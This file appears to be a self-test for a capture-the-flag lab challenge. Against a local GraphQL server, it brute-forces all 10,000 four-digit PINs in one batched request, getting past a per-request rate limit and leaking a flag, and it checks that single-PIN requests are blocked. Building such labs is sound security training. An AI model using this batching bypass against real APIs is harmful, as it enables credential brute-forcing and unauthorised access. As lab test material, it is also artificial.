// Self-check for vcpr-radio (M16) — GraphQL batching/aliasing rate-limit bypass.
import assert from "node:assert/strict";
import { createRadioServer } from "../app/server.js";

const FLAG = "RP{vcpr-radio_k1_selftest}";
const events = [];
const srv = createRadioServer({
  getFlag: () => FLAG,
  emitEvent: async (event, evidence) => (events.push({ event, evidence }), { ok: true, status: 200 }),
});
await new Promise((r) => srv.listen(0, "127.0.0.1", r));
const base = `http://127.0.0.1:${srv.address().port}`;
const gql = (payload) => fetch(base + "/graphql", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify(payload) });

try {
  assert.equal((await fetch(base + "/health")).status, 200);

  // Public field works.
  const pub = await (await gql({ query: "{ station { name frequency } }" })).json();
  assert.equal(pub.data.station.frequency, "107.7 FM");

  // BATCHING: one HTTP request, 10000 operations covering every PIN. This is the
  // exploit, and it is a single request, so the per-request rate limit never fires.
  const batch = [];
  for (let n = 0; n < 10000; n++) {
    const pin = String(n).padStart(4, "0");
    batch.push({ query: `{ r: checkPin(pin:"${pin}"){ ok transcript station_key } }` });
  }
  const res = await gql(batch);
  assert.equal(res.status, 200, "the batched sweep is a single request, under the limit");
  const arr = await res.json();
  assert.equal(arr.length, 10000);
  const hit = arr.find((x) => x.data.r && x.data.r.ok === true);
  assert.ok(hit, "exactly one PIN matches");
  assert.equal(hit.data.r.station_key, FLAG, "sealed record returns the flag");
  assert.ok(hit.data.r.transcript.includes("whistler_"), "story artifact present");

  assert.equal(events.length, 1);
  assert.equal(events[0].event, "impact.proven");
  assert.equal(events[0].evidence.action, "sealed_call_disclosed");

  // Contrast: brute-forcing ONE PIN PER REQUEST is what the rate limit stops.
  // (We already spent 2 requests above: station + batch. A few more trip the cap.)
  let blocked = false;
  for (let i = 0; i < 8; i++) {
    const r = await gql({ query: `{ checkPin(pin:"${String(i).padStart(4, "0")}"){ ok } }` });
    if (r.status === 429) { blocked = true; break; }
  }
  assert.ok(blocked, "per-request rate limit must trigger a 429 for single PIN checks");

  // Aliasing also works: many checkPin fields in ONE query (shown on a fresh limiter is
  // unnecessary here — batching already proved the bypass; aliasing is parsed identically).

  console.log("[vcpr-radio] self-test OK — one batched request sweeps all 10000 PINs and leaks the sealed call; single-PIN requests hit the 429 limit.");
} finally {
  srv.close();
}
